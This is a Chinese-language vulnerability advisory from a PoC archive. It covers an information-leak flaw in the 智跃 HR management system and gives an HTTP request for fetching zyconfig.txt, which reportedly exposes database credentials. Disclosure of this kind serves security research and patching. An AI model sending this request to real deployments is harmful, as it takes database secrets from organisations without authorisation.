---
title: 智跃人力资源管理系统 zyconfig.txt 存在敏感信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄漏
vendor: ''
product: 智跃人力资源管理系统
published: '2025-11-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10322.html
biupoc_url: https://poc.biu.life/ti/eUrFNBWl9alfhGB9dPhTHl4ze9BbS8ORRWhP06pg3iWSpmS3pQH-y9qTTVK662YzzsI4fB6sU1lzYsDjou3wWKEeM4NraEC-sfMoQKsaQMvF6j6NfHoi2iT4tW8Uod5flY0fEow
references:
- https://www.ddpoc.com/DVB-2025-10322.html
- https://cn-sec.com/archives/4679514.html
- https://wiki.shikangsi.com/post/6006/
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-51842
- https://www.gm7.org/archives/341
- https://47.114.112.33/DVB-2025-10322.html
- https://wiki.shikangsi.com/list/wiki/
---

# 智跃人力资源管理系统 zyconfig.txt 存在敏感信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eUrFNBWl9alfhGB9dPhTHl4ze9BbS8ORRWhP06pg3iWSpmS3pQH-y9qTTVK662YzzsI4fB6sU1lzYsDjou3wWKEeM4NraEC-sfMoQKsaQMvF6j6NfHoi2iT4tW8Uod5flY0fEow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄漏
- **影响产品**：智跃人力资源管理系统
- **收录日期**：2025-11-10
- **PoC 状态**：Public

## 描述

智跃人力资源管理系统是东莞市智跃软件科技有限公司研发的一个为企业提供数字化管理解决方案软件系统，它集成了人事、考勤、薪资等多个功能模块，智跃人力资源管理系统zyconfig.txt 敏感信息泄露，攻击者可获取系统数据库敏感信息

## PoC

```http
GET /resource/servs/file/zyconfig.txt HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
```

独立文件：[`pocs/2025/2025_智跃人力资源管理系统-zyconfig-txt-存在敏感信息泄露漏洞.http`](../../pocs/2025/2025_智跃人力资源管理系统-zyconfig-txt-存在敏感信息泄露漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10322.html
- https://cn-sec.com/archives/4679514.html
- https://wiki.shikangsi.com/post/6006/
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-51842
- https://www.gm7.org/archives/341
- https://47.114.112.33/DVB-2025-10322.html
- https://wiki.shikangsi.com/list/wiki/
